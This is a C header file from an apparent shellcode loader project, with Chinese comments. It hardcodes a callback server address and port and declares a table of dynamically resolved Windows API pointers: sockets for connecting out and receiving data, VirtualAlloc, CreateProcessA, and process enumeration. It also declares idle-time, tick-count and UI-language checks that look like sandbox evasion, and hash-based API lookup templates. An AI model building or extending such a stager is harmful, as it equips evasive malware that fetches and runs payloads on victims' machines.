#pragma once
#include "../shellcode.h"

// 编译期配置：改用立即数，避免任何需要基址的绝对数据引用。
// 修改端口/IP 后重新编译本段即可。
#define SHELLCODE_SERVER_PORT 7878
#define SHELLCODE_SERVER_IP1  127
#define SHELLCODE_SERVER_IP2  0
#define SHELLCODE_SERVER_IP3  0
#define SHELLCODE_SERVER_IP4  1

struct Mysockaddr_in {
	short   sin_family;
	unsigned short sin_port;
	in_addr sin_addr;
	char    sin_zero[8];
};

typedef struct tagPROCESSENTRY32
{
	DWORD   dwSize;
	DWORD   cntUsage;
	DWORD   th32ProcessID;          // this process
	unsigned long th32DefaultHeapID;
	DWORD   th32ModuleID;           // associated exe
	DWORD   cntThreads;
	DWORD   th32ParentProcessID;    // this process's parent process
	LONG    pcPriClassBase;         // Base priority of process's threads
	DWORD   dwFlags;
	CHAR    szExeFile[MAX_PATH];    // Path
} PROCESSENTRY32;


//函数指针声明
typedef int (WINAPI* PFN_MessageBoxA)(HWND, LPCSTR, LPCSTR, UINT);
typedef HMODULE(WINAPI* PFN_LoadLibraryA)(LPCSTR);
typedef FARPROC(WINAPI* PFN_GetProcAddress)(HMODULE, LPCSTR);

typedef LPVOID(WINAPI* PFN_VirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
typedef int (WINAPI* PFN_WSAStartup)(WORD, LPWSADATA);
typedef unsigned int(WINAPI* PFN_socket)(int, int, int);
typedef int (WINAPI* PFN_connect)(unsigned int, const struct sockaddr*, int);
typedef unsigned long (WINAPI* PFN_InetAddr)(const char*);
typedef int (WINAPI* PFN_recv)(unsigned int, char*, int, int);
typedef int (WINAPI* PFN_closesocket)(unsigned int);
typedef int (WINAPI* PFN_WSACleanup)();
typedef unsigned short (WINAPI* PFN_htons)(unsigned short);
//typedef int (WINAPI* PFN_inet_pton)(int, const char*, void*);
typedef HANDLE(WINAPI* PFN_CreateMutexA)(LPSECURITY_ATTRIBUTES, BOOL, LPCSTR);
typedef DWORD(WINAPI* PFN_GetLastError)(void);

typedef DWORD(WINAPI* PFN_WaitForSingleObject)(_In_ HANDLE, _In_ DWORD);
typedef HANDLE(WINAPI* PFN_GetCurrentThread)(VOID);

typedef HANDLE(WINAPI* PFN_CreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef BOOL(WINAPI* PFN_LockFileEx)(HANDLE, DWORD, DWORD, DWORD, DWORD, LPOVERLAPPED);
typedef BOOL(WINAPI* PFN_UnlockFileEx)(HANDLE, DWORD, DWORD, DWORD, LPOVERLAPPED);
typedef BOOL(WINAPI* PFN_CloseHandle)(HANDLE);
typedef BOOL(WINAPI* PFN_DeleteFileA)(LPCSTR);

typedef HANDLE(WINAPI* PFN_CreateToolhelp32Snapshot)(DWORD, DWORD);
typedef BOOL(WINAPI* PFN_Process32First)(HANDLE, PROCESSENTRY32*);
typedef BOOL(WINAPI* PFN_Process32Next)(HANDLE, PROCESSENTRY32*);
typedef int(WINAPI* PFN__stricmp)(char const*, char const*);

typedef BOOL(WINAPI* PFN_GetLastInputInfo)(PLASTINPUTINFO);
typedef DWORD(WINAPI* PFN_GetTickCount)(void);

typedef int (WINAPI* PFN_MessageBoxA) (HWND, LPCSTR, LPCSTR, UINT);
typedef LANGID(WINAPI* PFN_GetUserDefaultUILanguage)(void);

typedef BOOL(WINAPI* PFN_CreateProcessA)(
	_In_opt_ LPCSTR lpApplicationName,
	_Inout_opt_ LPSTR lpCommandLine,
	_In_opt_ LPSECURITY_ATTRIBUTES lpProcessAttributes,
	_In_opt_ LPSECURITY_ATTRIBUTES lpThreadAttributes,
	_In_ BOOL bInheritHandles,
	_In_ DWORD dwCreationFlags,
	_In_opt_ LPVOID lpEnvironment,
	_In_opt_ LPCSTR lpCurrentDirectory,
	_In_ LPSTARTUPINFOA lpStartupInfo,
	_Out_ LPPROCESS_INFORMATION lpProcessInformation
	);

typedef BOOL(WINAPI* PFN_Wow64DisableWow64FsRedirection)(PVOID*);

typedef void* (WINAPI* PFN_memset)(
	_Out_writes_bytes_all_(_Size) void* _Dst,
	_In_                          int    _Val,
	_In_                          size_t _Size
	);


#define TH32CS_SNAPPROCESS  0x00000002

typedef	struct SellcodeEvn
{
	PFN_MessageBoxA m_pfnMessageBoxA;
	//PFN_MessageBoxA m_pfnMessageBoxA;
	PFN_LoadLibraryA m_pfnLoadLibraryA;
	PFN_GetProcAddress m_pfnGetProcAddress;

	PFN_VirtualAlloc m_pfnVirtualAlloc;

	PFN_WSAStartup	m_pfnWSAStartup;
	PFN_socket		m_pfnSocket;
	PFN_connect		m_pfnConnect;
	PFN_InetAddr	m_pfnInetAddr;
	PFN_recv		m_pfnRecv;
	PFN_closesocket	m_pfnClosesocket;
	PFN_WSACleanup	m_pfnWSACleanup;
	PFN_htons		m_pfnHtons;
	//PFN_inet_pton	m_pfnInetPton;

	PFN_CreateMutexA m_pfnCreateMutexA;
	PFN_GetLastError m_pfnGetLastError;

	PFN_CreateFileA  m_pfnCreateFileA;
	PFN_LockFileEx	 m_pfnLockFileEx;
	PFN_UnlockFileEx m_pfnUnlockFileEx;
	PFN_CloseHandle	 m_pfnCloseHandle;
	PFN_DeleteFileA	 m_pfnDeleteFileA;

	PFN_CreateToolhelp32Snapshot	m_pfnCreateToolhelp32Snapshot;
	PFN_Process32First				m_pfnProcess32First;
	PFN_Process32Next				m_pfnProcess32Next;
	PFN__stricmp					m_pfn_stricmp;

	PFN_WaitForSingleObject		m_pfnWaitForSingleObject;
	PFN_GetCurrentThread		m_pfnGetCurrentThread;

	PFN_GetLastInputInfo m_pGetLastInputInfo;
	PFN_GetTickCount m_pGetTickCount;
	PFN_GetUserDefaultUILanguage m_pfnGetUserDefaultUILanguage;

	PFN_CreateProcessA m_pfnCreateProcessA;

	PFN_Wow64DisableWow64FsRedirection m_pfnWow64DisableWow64FsRedirection;
	PFN_memset m_pfnmemset;

}SCENV, * PSCENV;


//模板
//typedef LPVOID(*pFindHash)(HANDLE hand, int hash);
//SC_EXPORT_DATA(pFindHash, import_FindHash)

//
//typedef int (*pHashEncode)(const char* data);
//SC_EXPORT_DATA(pHashEncode, import_HashEncode)
//
//typedef BOOL (*pFindProcessByHash)(int processNameHash, PSCENV pEnv);
//SC_EXPORT_DATA(pFindProcessByHash,import_FindProcessByHash)
//SC_EXPORT_DATA(InitEnv, import_adda)